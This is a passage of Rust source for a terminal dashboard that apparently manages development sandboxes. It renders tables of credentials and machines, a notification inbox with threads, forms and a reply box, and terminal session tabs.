        .style(Style::default().add_modifier(Modifier::DIM));
    let width = |f: fn(&CredRow) -> usize, title: &str| rows.iter().map(f).max().unwrap_or(0).max(title.len()) as u16;
    let widths = [
        Constraint::Min(24),
        Constraint::Length(width(|r| cols(&r.kind), "KIND")),
        Constraint::Length(width(|r| cols(&r.source), "SOURCE")),
        Constraint::Length(width(|r| cols(&r.token.0), "TOKEN")),
        Constraint::Length(width(|r| cols(&r.expires.0), "EXPIRES")),
        Constraint::Length("INSTANCES".len() as u16),
    ];
    let table_rows: Vec<Row> = rows
        .iter()
        .map(|r| {
            Row::new([
                Cell::from(Line::from(shaded_spans(&r.name))),
                Cell::from(r.kind.clone()),
                Cell::from(Span::styled(r.source.clone(), shade_style(Shade::Dim))),
                Cell::from(Span::styled(r.token.0.clone(), shade_style(r.token.1))),
                Cell::from(Span::styled(r.expires.0.clone(), shade_style(r.expires.1))),
                Cell::from(Span::styled(r.instances.0.clone(), shade_style(r.instances.1))),
            ])
        })
        .collect();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Credentials.title());
    let table = Table::new(table_rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(Style::default().fg(SELECTION).add_modifier(Modifier::BOLD));
    render_table(frame, app, table, rows.len(), area, dash_border_style(term_focused));
}

fn render_table(frame: &mut Frame, app: &App, table: Table, len: usize, area: Rect, border: Style) {
    let body = Block::bordered().inner(area);
    let fit = usize::from(body.height.saturating_sub(1)).max(1);
    let offset = scroll_offset(app.table_offset(), app.selected(), len, fit);
    app.set_table_offset(offset);
    let mut state = TableState::default().with_offset(offset).with_selected(Some(app.selected()));
    frame.render_stateful_widget(table, area, &mut state);
    if body.height < 3 {
        return;
    }
    let x = area.right() - 1;
    if offset > 0 {
        frame.buffer_mut().set_string(x, body.y + 1, "▲", border);
    }
    if offset + fit < len {
        frame.buffer_mut().set_string(x, body.bottom() - 1, "▼", border);
    }
}

fn capacity_text(c: Option<&crate::serve::capacity::Capacity>) -> String {
    use crate::serve::capacity;
    let summary = capacity::summary(c);
    match c.and_then(capacity::over_note) {
        Some(note) => format!("{summary}  {note}"),
        None => summary,
    }
}

fn machine_name_text(m: &crate::serve::snapshots::SnapshotMachine) -> String {
    match crate::serve::fleet::graph::exposed_note(m.exposed_by.as_deref()) {
        Some(note) => format!("{}  {note}", m.name),
        None => m.name.clone(),
    }
}

fn machine_row(m: &crate::serve::snapshots::SnapshotMachine) -> Row<'_> {
    use crate::serve::snapshots::LinkState;
    let state = match &m.error {
        Some(e) => format!("{}: {e}", m.state.as_str()),
        None => m.state.as_str().to_string(),
    };
    let style = match m.state {
        LinkState::Connected => Style::default().fg(Color::Green),
        LinkState::Connecting => Style::default().fg(Color::Yellow),
        LinkState::Unreachable => Style::default().fg(Color::Red),
        LinkState::Idle => Style::default(),
    };
    let name = match crate::serve::fleet::graph::exposed_note(m.exposed_by.as_deref()) {
        Some(note) => Line::from(vec![
            Span::styled(m.name.clone(), Style::default().fg(ACCENT)),
            Span::styled(format!("  {note}"), Style::default().fg(Color::Yellow)),
        ]),
        None => Line::from(Span::styled(m.name.clone(), Style::default().fg(ACCENT))),
    };
    Row::new([
        Cell::from(name),
        match (&m.via, &m.target) {
            (Some(control_plane), _) => Cell::from(Span::styled(format!("via {control_plane}"), Style::default().add_modifier(Modifier::DIM))),
            (None, Some(target)) => Cell::from(target.clone()),
            (None, None) => Cell::from(Span::styled("inbound", Style::default().add_modifier(Modifier::DIM))),
        },
        Cell::from(Span::styled(state, style)),
        Cell::from(if m.agent { "on" } else { "off" }),
        Cell::from(m.version.clone().unwrap_or_else(|| "-".to_string())),
        {
            let over = m.capacity.as_ref().is_some_and(|c| !crate::serve::capacity::over_caps(c).is_empty());
            let style = if over { Style::default().fg(Color::Yellow) } else { Style::default() };
            Cell::from(Span::styled(capacity_text(m.capacity.as_ref()), style))
        },
    ])
}

fn draw_inbox(frame: &mut Frame, app: &App, area: Rect) {
    let (_top, _detail, terms_area) = content_areas(app, area);
    let region = inbox_region(area, terms_area.is_some());
    let (list_area, thread_area) = inbox_areas(region, app.inbox.split_pct);
    draw_inbox_list(frame, app, list_area);
    draw_inbox_pane(frame, app, thread_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn inbox_region(area: Rect, terms_open: bool) -> Rect {
    if terms_open {
        open_bottom_split(area).0
    } else {
        area
    }
}

pub(crate) fn inbox_split_rect(frame: Rect, prompt_open: bool, terms_open: bool) -> Rect {
    inbox_region(frame_content_area(frame, prompt_open), terms_open)
}

pub(crate) fn inbox_divider_col(region: Rect, split_pct: u16) -> u16 {
    inbox_areas(region, split_pct).1.x
}

fn inbox_areas(area: Rect, split_pct: u16) -> (Rect, Rect) {
    let [list, thread] =
        Layout::horizontal([Constraint::Percentage(split_pct), Constraint::Min(0)]).areas(area);
    (list, thread)
}

fn zone_border_style(app: &App, zone: InboxFocus) -> Style {
    if app.focus == Focus::Dashboard && app.inbox.focus == zone {
        Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
    } else {
        Style::default().add_modifier(Modifier::DIM)
    }
}

fn cols(s: &str) -> usize {
    Span::raw(s).width()
}

pub(crate) fn truncate(s: &str, width: usize) -> String {
    if cols(s) <= width {
        return s.to_string();
    }
    if width == 0 {
        return String::new();
    }
    let mut out = String::new();
    let mut used = 0;
    let mut buf = [0u8; 4];
    for ch in s.chars() {
        let w = cols(ch.encode_utf8(&mut buf));
        if used + w > width - 1 {
            break;
        }
        out.push(ch);
        used += w;
    }
    out.push('…');
    out
}

const FIT_MIN_LEFT: usize = 8;

fn fit(left: &str, right: &str, width: usize) -> (String, String) {
    let (lw, rw) = (cols(left), cols(right));
    if rw == 0 {
        return (truncate(left, width), String::new());
    }
    if lw + 1 + rw <= width {
        return (left.to_string(), right.to_string());
    }
    if width >= rw + 1 + lw.min(FIT_MIN_LEFT) {
        return (truncate(left, width - rw - 1), right.to_string());
    }
    (truncate(left, width), String::new())
}

fn restyle(parts: &[(String, Style)], fitted: &str) -> Vec<Span<'static>> {
    let mut chars = fitted.chars();
    let mut out = Vec::new();
    for (text, style) in parts {
        let piece: String = chars.by_ref().take(text.chars().count()).collect();
        if piece.is_empty() {
            break;
        }
        out.push(Span::styled(piece, *style));
    }
    out
}

fn card_chip(t: &Thread) -> Vec<(String, Style)> {
    chip(t)
        .into_iter()
        .flat_map(|(tone, text)| match tone {
            Tone::Text => styled_parts(markdown::inline_spans(&text), tone_style(tone)),
            _ => vec![(text, tone_style(tone))],
        })
        .collect()
}

fn styled_parts(spans: Vec<Span<'static>>, base: Style) -> Vec<(String, Style)> {
    spans.into_iter().map(|s| (s.content.into_owned(), base.patch(s.style))).collect()
}

const CARD_TINT: Color = Color::Indexed(236);
const CARD_SELECTED_FG: Color = Color::Indexed(252);
const ACCENT_DIM: Color = Color::Rgb(110, 85, 160);

const CARD_ROWS: usize = 3;

fn card_line(
    left: &[(String, Style)],
    right: (String, Style),
    width: usize,
    bar: Option<Color>,
    base: Style,
) -> Line<'static> {
    let mut spans = vec![match bar {
        Some(color) => Span::styled("▌", Style::default().fg(color)),
        None => Span::raw(" "),
    }];
    let avail = width.saturating_sub(2);
    let plain: String = left.iter().map(|(s, _)| s.as_str()).collect();
    let (l, r) = fit(&plain, &right.0, avail);
    let used = cols(&l) + cols(&r);
    spans.extend(restyle(left, &l));
    spans.push(Span::raw(" ".repeat(avail.saturating_sub(used))));
    if !r.is_empty() {
        spans.push(Span::styled(r, right.1));
    }
    if width >= 2 {
        spans.push(Span::raw(" "));
    }
    Line::from(spans).style(base)
}

fn card_lines(t: &Thread, width: usize, selected: bool, focused: bool, now: u64, utc_offset: i64) -> [Line<'static>; 2] {
    let dim = Style::default().add_modifier(Modifier::DIM);
    let fade = |s: Style| if t.archived { s.add_modifier(Modifier::DIM) } else { s };
    let title_style = if t.unread { Style::default().add_modifier(Modifier::BOLD) } else { Style::default() };
    let mut title = match t.kind {
        Kind::Guard | Kind::Ask => vec![(crate::inbox::sanitize(&title_of(t)), fade(title_style))],
        _ => styled_parts(markdown::inline_spans(&title_of(t)), fade(title_style)),
    };
    if t.link.is_some() || t.head().is_some_and(|r| r.link.is_some()) {
        title.push((" ↗".into(), fade(Style::default().fg(Color::Blue))));
    }
    if t.archived {
        title.push((" · archived".into(), dim));
    }
    let chip: Vec<(String, Style)> = card_chip(t).into_iter().map(|(s, style)| (s, fade(style))).collect();
    let age = (short_age(t.changed_at(), now, utc_offset), dim);
    let from = (t.owner_name.clone(), dim);
    let (bar, base) = if selected {
        let bar = if focused { ACCENT } else { ACCENT_DIM };
        (Some(bar), Style::default().bg(CARD_TINT).fg(CARD_SELECTED_FG))
    } else {
        (None, Style::default())
    };
    [
        card_line(&title, age, width, bar, base),
        card_line(&chip, from, width, bar, base),
    ]
}

fn card_offset(prev: usize, selected: usize, len: usize, height: usize) -> usize {
    scroll_offset(prev, selected, len, ((height + 1) / CARD_ROWS).max(1))
}

fn scroll_offset(prev: usize, selected: usize, len: usize, fit: usize) -> usize {
    let mut off = prev.min(len.saturating_sub(fit));
    if selected < off {
        off = selected;
    } else if selected >= off + fit {
        off = selected + 1 - fit;
    }
    off
}

fn view_short(view: View) -> &'static str {
    match view {
        View::NeedsYou => "Needs",
        other => other.title(),
    }
}

fn view_strip(current: View, counts: [usize; 4], width: usize) -> Line<'static> {
    Line::from(view_strip_parts(current, counts, width).into_iter().map(|(s, _)| s).collect::<Vec<_>>())
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum StripHit {
    Prev,
    Next,
    View(View),
}

fn view_strip_parts(current: View, counts: [usize; 4], width: usize) -> Vec<(Span<'static>, Option<StripHit>)> {
    let dim = Style::default().add_modifier(Modifier::DIM);
    let build = |counts_on: bool, short: bool| {
        let first = current == View::ALL[0];
        let last = current == View::ALL[View::ALL.len() - 1];
        let mut spans = vec![
            (Span::raw(" "), None),
            (Span::styled("‹ ", if first { dim } else { Style::default() }), Some(StripHit::Prev)),
        ];
        for (i, view) in View::ALL.iter().enumerate() {
            if i > 0 {
                spans.push((Span::styled(" │ ", dim), None));
            }
            let style = if *view == current {
                Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
            } else {
                dim
            };
            let hit = Some(StripHit::View(*view));
            spans.push((Span::styled(if short { view_short(*view) } else { view.title() }, style), hit));
            if counts_on && counts[i] > 0 {
                spans.push((Span::styled(format!(" {}", counts[i]), dim), hit));
            }
        }
        spans.push((Span::styled(" ›", if last { dim } else { Style::default() }), Some(StripHit::Next)));
        spans
    };
    let width_of = |parts: &[(Span, Option<StripHit>)]| parts.iter().map(|(s, _)| s.width()).sum::<usize>();
    [(true, false), (false, false)]
        .into_iter()
        .map(|(c, s)| build(c, s))
        .find(|p| width_of(p) <= width)
        .unwrap_or_else(|| build(false, true))
}

pub(crate) fn view_strip_hit(current: View, counts: [usize; 4], width: usize, x: u16) -> Option<StripHit> {
    let mut start = 0;
    for (span, hit) in view_strip_parts(current, counts, width) {
        let end = start + span.width();
        if (start..end).contains(&(x as usize)) {
            return hit;
        }
        start = end;
    }
    None
}

fn inbox_list_areas(area: Rect) -> (Rect, Rect) {
    let [strip, list] = Layout::vertical([Constraint::Length(1), Constraint::Min(0)]).areas(area);
    (strip, list)
}

fn card_at(inner: Rect, offset: usize, len: usize, row: u16) -> Option<usize> {
    if row < inner.y || row >= inner.bottom() {
        return None;
    }
    let rel = (row - inner.y) as usize;
    let pos = offset + rel / CARD_ROWS;
    (rel % CARD_ROWS != CARD_ROWS - 1 && pos < len).then_some(pos)
}

fn focused_reply(app: &App) -> Option<&TextArea> {
    app.inbox.reply.as_ref().filter(|_| app.inbox.focus == InboxFocus::Input).map(|r| &r.line)
}

fn composer_text(app: &App) -> Option<&TextArea> {
    app.form_text_edit().or_else(|| focused_reply(app))
}

fn compose_hint(t: &Thread) -> Option<&str> {
    t.compose.as_ref()?.hint.as_deref().filter(|h| !h.trim().is_empty())
}

fn pane_bottom_rows(t: &Thread, reply: Option<&TextArea>, form_edit: bool, width: u16) -> u16 {
    if let (true, Some(edit)) = (form_edit, reply) {
        return 2 + edit.height(width.saturating_sub(2));
    }
    match (t.kind, &t.compose) {
        (_, Some(_)) => {
            2 + reply.map_or(1, |r| r.height(width.saturating_sub(2))) + u16::from(compose_hint(t).is_some())
        }
        (Kind::Thread, None) => 1,
        (Kind::Notify | Kind::Guard | Kind::Ask, None) => 0,
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct PaneAreas {
    header: Rect,
    sep: Rect,
    forms: Rect,
    feed: Rect,
    bottom: Rect,
}

fn pane_areas(inner: Rect, header: u16, forms: u16, bottom: u16) -> PaneAreas {
    let bottom = bottom.min(inner.height);
    let header = header.min(inner.height - bottom);
    let sep = 1.min(inner.height - bottom - header);
    let rest = inner.height - bottom - header - sep;
    let forms = forms.min(inner.height / 2).min(rest);
    let feed = rest - forms;
    let row = |y: u16, height: u16| Rect { y, height, ..inner };
    let top = inner.y + header + sep;
    PaneAreas {
        header: row(inner.y, header),
        sep: row(inner.y + header, sep),
        forms: row(top, forms),
        feed: row(top + forms, feed),
        bottom: row(top + forms + feed, bottom),
    }
}

struct FormRows {
    lines: Vec<Line<'static>>,
    spots: Vec<FormSpot>,
    focus: Option<std::ops::Range<usize>>,
}

struct PaneLayout {
    header: Vec<Line<'static>>,
    forms: FormRows,
    areas: PaneAreas,
}

fn thread_pane_layout(app: &App, t: &Thread, inner: Rect) -> PaneLayout {
    let child = app.thread_child(t);
    let header = header_lines(&pane_header(t, child.as_ref(), app.thread_target_stopped(t), app.utc_offset), inner.width, app.inbox.raw);
    let rows = header.len().min(u16::MAX as usize) as u16;
    let forms = form_rows(app, t, inner.width);
    let want = forms.lines.len().min(u16::MAX as usize) as u16;
    let bottom = pane_bottom_rows(t, composer_text(app), app.form_text_edit().is_some(), inner.width);
    let areas = pane_areas(inner, rows, want, bottom);
    PaneLayout { header, forms, areas }
}

fn form_rows(app: &App, t: &Thread, width: u16) -> FormRows {
    let mut out = FormRows { lines: Vec::new(), spots: Vec::new(), focus: None };
    let width = width as usize;
    if width < 8 {
        return out;
    }
    let inner = width - 4;
    for (fi, p) in pinned_forms(t).iter().enumerate() {
        let cursor = app.form_cursor(t.id, p.message);
        let style = if cursor.is_some() && app.focus == Focus::Dashboard {
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
        } else {
            Style::default().add_modifier(Modifier::DIM)
        };
        let spot = |question| FormSpot { form: fi, question };
        let title = truncate(&crate::inbox::sanitize(form_title(p.form)), width.saturating_sub(6));
        let right = if cols(&title) + 17 <= width { " open form " } else { "" };
        let fill = width.saturating_sub(cols(&title) + cols(right) + 4);
        out.lines.push(Line::from(vec![
            Span::styled("╭ ", style),
            Span::styled(title, style.remove_modifier(Modifier::DIM).add_modifier(Modifier::BOLD)),
            Span::styled(format!(" {}{right}╮", "─".repeat(fill)), style),
        ]));
        out.spots.push(spot(None));
        let content = form_lines(p.form, p.record, cursor.as_ref(), inner);
        for (li, line) in content.lines.iter().enumerate() {
            let question = content.questions.iter().position(|r| r.contains(&li));
            let start = out.lines.len();
            for (row, _) in pane_rows(line, inner as u16, app.inbox.raw) {
                let pad = inner.saturating_sub(row.width());
                let mut spans = vec![Span::styled("│ ", style)];
                spans.extend(row.spans);
                spans.push(Span::raw(" ".repeat(pad)));
                spans.push(Span::styled(" │", style));
                out.lines.push(Line::from(spans));
                out.spots.push(spot(question));
            }
            if let (Some(c), Some(q)) = (&cursor, question) {
                if c.question == q {
                    let r = out.focus.get_or_insert(start..start);
                    r.end = out.lines.len();
                }
            }
        }
        out.lines.push(Line::from(Span::styled(format!("╰{}╯", "─".repeat(width - 2)), style)));
        out.spots.push(spot(None));
    }
    out
}

fn cut_spans(spans: Vec<Span<'static>>, width: usize) -> Vec<Span<'static>> {
    let parts: Vec<(String, Style)> = spans.into_iter().map(|s| (s.content.into_owned(), s.style)).collect();
    let plain: String = parts.iter().map(|(s, _)| s.as_str()).collect();
    restyle(&parts, &truncate(&plain, width))
}

fn header_lines(rows: &[HeaderRow], width: u16, raw: bool) -> Vec<Line<'static>> {
    let width = width as usize;
    let dim = Style::default().add_modifier(Modifier::DIM);
    let mut out = Vec::new();
    for row in rows {
        match row {
            HeaderRow::Line { left, right } => {
                let parts: Vec<(String, Style)> =
                    pane_spans(left, raw).into_iter().map(|s| (s.content.into_owned(), s.style)).collect();
                let plain: String = parts.iter().map(|(s, _)| s.as_str()).collect();
                let right = right.as_deref().map(crate::inbox::sanitize).unwrap_or_default();
                let (l, r) = fit(&plain, &right, width);
                let mut spans = restyle(&parts, &l);
                if !r.is_empty() {
                    spans.push(Span::raw(" ".repeat(width.saturating_sub(cols(&l) + cols(&r)))));
                    spans.push(Span::styled(r, dim));
                }
                out.push(Line::from(spans));
            }
            HeaderRow::Buttons(buttons) => {
                let mut cur: Vec<Span<'static>> = Vec::new();
                let mut used = 0;
                for b in buttons {
                    let spans = pane_spans(b, raw);
                    let w: usize = spans.iter().map(Span::width).sum();
                    if used > 0 && used + 2 + w > width {
                        out.push(Line::from(std::mem::take(&mut cur)));
                        used = 0;
                    }
                    if used > 0 {
                        cur.push(Span::raw("  "));
                        used += 2;
                    }
                    used += w.min(width);
                    cur.extend(cut_spans(spans, width));
                }
                if !cur.is_empty() {
                    out.push(Line::from(cur));
                }
            }
        }
    }
    out
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum InboxHit {
    Strip(StripHit),
    Card(usize),
    ListBlank,
    Thread,
    Form(Option<FormSpot>),
    Input,
    Hint,
}

pub(crate) fn inbox_hit(app: &App, frame: Rect, col: u16, row: u16) -> Option<InboxHit> {
    let at = Position::new(col, row);
    let region = inbox_split_rect(frame, app.prompt.is_some(), !app.terms.is_empty());
    if !region.contains(at) {
        return None;
    }
    let (list, thread) = inbox_areas(region, app.inbox.split_pct);
    if list.contains(at) {
        let (strip, block) = inbox_list_areas(list);
        if strip.contains(at) {
            let counts = View::ALL.map(|v| app.inbox.count(v));
            return view_strip_hit(app.inbox.view, counts, strip.width as usize, col - strip.x).map(InboxHit::Strip);
        }
        let inner = Block::bordered().inner(block);
        let card = card_at(inner, app.inbox.list_offset(), app.inbox.rows().len(), row);
        return Some(match card {
            Some(pos) if inner.contains(at) => InboxHit::Card(pos),
            _ => InboxHit::ListBlank,
        });
    }
    let Some(t) = app.selected_inbox_thread() else {
        return Some(InboxHit::Thread);
    };
    let inner = Block::bordered().inner(thread);
    let PaneLayout { forms, areas, .. } = thread_pane_layout(app, t, inner);
    if areas.forms.contains(at) {
        let row = (row - areas.forms.y) as usize + app.inbox.forms_scroll();
        return Some(InboxHit::Form(forms.spots.get(row).copied()));
    }
    if !areas.bottom.contains(at) {
        Some(InboxHit::Thread)
    } else if app.form_text_edit().is_some() {
        Some(InboxHit::Form(None))
    } else if t.compose.is_some() {
        Some(InboxHit::Input)
    } else {
        Some(InboxHit::Hint)
    }
}

fn draw_inbox_list(frame: &mut Frame, app: &App, area: Rect) {
    let (strip_area, list_area) = inbox_list_areas(area);
    let counts = View::ALL.map(|v| app.inbox.count(v));
    frame.render_widget(Paragraph::new(view_strip(app.inbox.view, counts, strip_area.width as usize)), strip_area);
    let block = Block::default()
        .borders(Borders::ALL)
        .border_type(BorderType::Rounded)
        .border_style(zone_border_style(app, InboxFocus::List))
        .title(" Inbox ");
    let inner = block.inner(list_area);
    frame.render_widget(block, list_area);
    app.add_region(RegionId::InboxList, inner);
    let dim = Style::default().add_modifier(Modifier::DIM);
    let rows = app.inbox.rows();
    if rows.is_empty() {
        let text = if app.inbox.threads().is_empty() {
            "no notifications — containers send them with `devsbd notify \"…\"`".to_string()
        } else {
            format!("nothing in {} — ←/→ switch views", app.inbox.view.title())
        };
        let mut lines = vec![Line::default(); (inner.height as usize).saturating_sub(1) / 2];
        lines.push(Line::from(Span::styled(text, dim)).alignment(Alignment::Center));
        frame.render_widget(Paragraph::new(lines), inner);
        return;
    }
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs());
    let selected = app.selected().min(rows.len() - 1);
    let height = inner.height as usize;
    let off = card_offset(app.inbox.list_offset(), selected, rows.len(), height);
    app.inbox.set_list_offset(off);
    let focused = app.focus == Focus::Dashboard && app.inbox.focus == InboxFocus::List;
    let threads = app.inbox.threads();
    let width = inner.width as usize;
    let mut lines: Vec<Line> = Vec::with_capacity(height + CARD_ROWS);
    for (pos, &i) in rows.iter().enumerate().skip(off) {
        if lines.len() >= height {
            break;
        }
        if pos > off {
            lines.push(Line::default());
        }
        lines.extend(card_lines(&threads[i], width, pos == selected, focused, now, app.utc_offset));
    }
    frame.render_widget(Paragraph::new(lines), inner);
}

fn level_style(level: Level) -> Style {
    match level {
        Level::Info => Style::default().add_modifier(Modifier::DIM),
        Level::Warn => Style::default().fg(Color::Yellow),
        Level::Error => Style::default().fg(Color::Red),
    }
}

fn state_style(state: State) -> Style {
    match state {
        State::NeedsYou => Style::default().fg(Color::Yellow),
        State::Active => Style::default(),
        State::Done => Style::default().add_modifier(Modifier::DIM),
    }
}

fn tone_style(tone: Tone) -> Style {
    match tone {
        Tone::Plain | Tone::Text | Tone::Markdown => Style::default(),
        Tone::Cursor => Style::default().add_modifier(Modifier::REVERSED),
        Tone::Dim => Style::default().add_modifier(Modifier::DIM),
        Tone::Bold | Tone::Title => Style::default().add_modifier(Modifier::BOLD),
        Tone::Link => Style::default().fg(Color::Blue),
        Tone::State(s) => state_style(s),
        Tone::Level(l) => level_style(l),
    }
}

fn pane_rows(line: &PaneLine, width: u16, raw: bool) -> Vec<(Line<'static>, select::RowMeta)> {
    if let [(Tone::Markdown, md)] = line.as_slice() {
        return if raw { markdown::raw_rows(md, width) } else { markdown::render_rows(md, width) };
    }
    markdown::wrap_rows(&pane_spans(line, raw), width as usize, &[], &[], false)
}

fn pane_spans(line: &PaneLine, raw: bool) -> Vec<Span<'static>> {
    let mut spans = Vec::new();
    for (tone, text) in line {
        let base = tone_style(*tone);
        match tone {
            Tone::Text | Tone::Title | Tone::Markdown if !raw => spans.extend(
                markdown::inline_spans(text).into_iter().map(|s| {
                    let style = base.patch(s.style);
                    s.style(style)
                }),
            ),
            Tone::Text | Tone::Title | Tone::Markdown => spans.push(Span::styled(markdown::fold(text), base)),
            _ => spans.push(Span::styled(crate::inbox::sanitize(text), base)),
        }
    }
    spans
}

fn draw_inbox_pane(frame: &mut Frame, app: &App, area: Rect) {
    let border = zone_border_style(app, InboxFocus::Thread);
    let block = Block::default()
        .borders(Borders::ALL)
        .border_type(BorderType::Rounded)
        .border_style(border)
        .title(if app.inbox.raw { " Thread · raw " } else { " Thread " });
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let dim = Style::default().add_modifier(Modifier::DIM);
    let Some(t) = app.selected_inbox_thread() else {
        let text = Line::from(Span::styled("no thread selected", dim)).alignment(Alignment::Center);
        frame.render_widget(Paragraph::new(text), inner);
        return;
    };
    let PaneLayout { header, forms, areas } = thread_pane_layout(app, t, inner);
    app.add_region(RegionId::InboxHeader, areas.header);
    frame.render_widget(Paragraph::new(header), areas.header);
    if areas.sep.height > 0 && area.width >= 2 {
        let rule = format!("├{}┤", "─".repeat(area.width as usize - 2));
        let row = Rect { x: area.x, width: area.width, ..areas.sep };
        frame.render_widget(Paragraph::new(Span::styled(rule, border)), row);
    }
    let (total, height) = (forms.lines.len(), areas.forms.height as usize);
    let follow = app.inbox.take_forms_follow();
    let off = forms_offset(app.inbox.forms_scroll(), forms.focus, total, height, follow);
    app.inbox.set_forms_scroll(off, total.saturating_sub(height));
    if height > 0 {
        let off = off.min(u16::MAX as usize) as u16;
        frame.render_widget(Paragraph::new(forms.lines).scroll((off, 0)), areas.forms);
    }
    let feed = areas.feed;
    let (lines, texts): (Vec<Line>, Vec<select::RowText>) = pane_feed(t, app.utc_offset)
        .iter()
        .flat_map(|l| pane_rows(l, feed.width, app.inbox.raw))
        .map(|(line, meta)| {
            let text = select::RowText::new(&line, meta);
            (line, text)
        })
        .unzip();
    let rows = lines.len().min(u16::MAX as usize) as u16;
    let max = rows.saturating_sub(feed.height);
    app.inbox.set_pane_max(max);
    let scroll = app.inbox.scroll.min(max);
    app.add_rows_region(RegionId::InboxThread, feed, scroll as usize, texts);
    frame.render_widget(Paragraph::new(lines).scroll((scroll, 0)), feed);
    let bottom = areas.bottom;
    if let (Some(edit), Some(q)) = (app.form_text_edit(), app.editing_question()) {
        let multiline = matches!(q.kind, crate::inbox::form::QuestionKind::Text { multiline: true, .. });
        let keys = if multiline { "enter/esc keep · alt-enter newline" } else { "enter/esc keep" };
        let label = markdown::fold(&q.label);
        let title = format!(" {} · {keys} ", truncate(&label, (bottom.width as usize).saturating_sub(cols(keys) + 8)));
        let placeholder = match &q.kind {
            crate::inbox::form::QuestionKind::Text { placeholder: Some(p), .. } => p.as_str(),
            _ => "",
        };
        draw_text_box(frame, app, Some(edit), &title, placeholder, InboxFocus::Form, bottom);
        return;
    }
    match &t.compose {
        Some(compose) => {
            let hint = compose_hint(t).filter(|_| bottom.height > 0);
            let input = Rect { height: bottom.height - u16::from(hint.is_some()), ..bottom };
            draw_reply_input(frame, app, compose.placeholder.as_deref(), input);
            if let Some(hint) = hint {
                let text = truncate(&crate::inbox::sanitize(hint), bottom.width as usize);
                let row = Rect { y: bottom.bottom() - 1, height: 1, ..bottom };
                frame.render_widget(Paragraph::new(Span::styled(text, dim)), row);
            }
        }
        None if bottom.height > 0 => {
            frame.render_widget(Paragraph::new(Span::styled("this thread takes no replies", dim)), bottom);
        }
        None => {}
    }
}

fn draw_reply_input(frame: &mut Frame, app: &App, placeholder: Option<&str>, area: Rect) {
    let reply = focused_reply(app);
    let title = if reply.is_some() { " enter sends · esc back " } else { " r reply " };
    let placeholder = placeholder.unwrap_or("reply to the owner");
    draw_text_box(frame, app, reply, title, placeholder, InboxFocus::Input, area);
}

fn draw_text_box(
    frame: &mut Frame,
    app: &App,
    text: Option<&TextArea>,
    title: &str,
    placeholder: &str,
    zone: InboxFocus,
    area: Rect,
) {
    let reply = text;
    let block = Block::default()
        .borders(Borders::ALL)
        .border_type(BorderType::Rounded)
        .border_style(zone_border_style(app, zone))
        .title(title.to_string());
    let inner = block.inner(area);
    let view = reply.map(|r| r.view(inner.width, inner.height));
    let lines: Vec<Line> = match &view {
        Some(v) if reply.is_some_and(|r| !r.input().is_empty()) => {
            v.lines.iter().map(|l| Line::from(l.clone())).collect()
        }
        _ => {
            vec![Line::from(Span::styled(placeholder.to_string(), Style::default().add_modifier(Modifier::DIM)))]
        }
    };
    frame.render_widget(Paragraph::new(lines).block(block), area);
    if let Some(v) = view {
        if app.focus == Focus::Dashboard && inner.width > 0 && inner.height > 0 {
            let (col, row) = v.caret;
            frame.set_cursor_position((inner.x + col.min(inner.width - 1), inner.y + row.min(inner.height - 1)));
        }
    }
}

pub(crate) fn terminal_tab_labels(app: &App) -> Vec<String> {
    app.terms
        .sessions()
        .iter()
        .enumerate()
        .map(|(i, s)| {
            if s.reconnecting() {
                match s.redial.as_ref().and_then(|r| r.attempt()).filter(|n| *n > 1) {
                    Some(n) => format!("{}:{} (reconnecting… {n})", i + 1, s.title),
                    None => format!("{}:{} (reconnecting…)", i + 1, s.title),
                }
            } else if s.exited() {
                format!("{}:{} (exited)", i + 1, s.title)
            } else {
                format!("{}:{}", i + 1, s.title)
            }
        })
        .collect()
}

fn terminal_tab_specs(app: &App) -> Vec<(String, bool, bool)> {
    let active = app.terms.active();
    terminal_tab_labels(app)
        .into_iter()
        .zip(app.terms.sessions())
        .enumerate()
        .map(|(i, (label, s))| (label, i == active, s.exited()))
        .collect()
}

fn terminal_tab_line(app: &App) -> Line<'static> {
    let mut spans: Vec<Span> = Vec::new();
    if app.focus == Focus::Terminal {
        spans.push(Span::styled(
            FOCUS_MARK,
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD),
        ));
    }
    for (i, (label, active, exited)) in terminal_tab_specs(app).into_iter().enumerate() {
        if i > 0 {
            spans.push(Span::raw("  "));
        }
        let style = if active && !exited {
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
        } else {
            Style::default().add_modifier(Modifier::DIM)
        };
        spans.push(Span::styled(label, style));
    }
    Line::from(spans)
}

fn draw_terminal_panel(frame: &mut Frame, app: &App, area: Rect) {
    let focused = app.focus == Focus::Terminal;
    let border_style = if focused {
        Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
    } else {
        Style::default().add_modifier(Modifier::DIM)
    };
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(border_style)
        .title(terminal_tab_line(app));

    let Some(session) = app.terms.active_session() else {
        frame.render_widget(block, area);
        return;
    };

    let Ok(mut parser) = session.parser().lock() else {
        frame.render_widget(block, area);
        return;
    };
    let screen = parser.screen_mut();
    if screen.mouse_protocol_mode() == vt100::MouseProtocolMode::None || session.exited() {
        app.add_terminal_region(block.inner(area), select::terminal_top(screen));
    }
    let screen = parser.screen();

    let mut cursor = Cursor::default();
    if !focused {
        cursor.hide();
    }
    let widget = PseudoTerminal::new(screen).block(block).cursor(cursor);
    frame.render_widget(&widget, area);
}

fn draw_instances(frame: &mut Frame, app: &App, area: Rect) {
    let snapshot = app.snapshot.as_ref();
    let nodes = app.visible_nodes();

    let (top, detail_area, terms_area) = content_areas(app, area);
    let panel_focused = app.focus == Focus::Terminal;

    if nodes.is_empty() {
        let table_area = draw_status_lines(frame, snapshot, top);
        let message = match (snapshot, &app.snapshot_error) {
            (Some(_), _) => "no sandboxes defined — check devsandboxes.toml".to_string(),
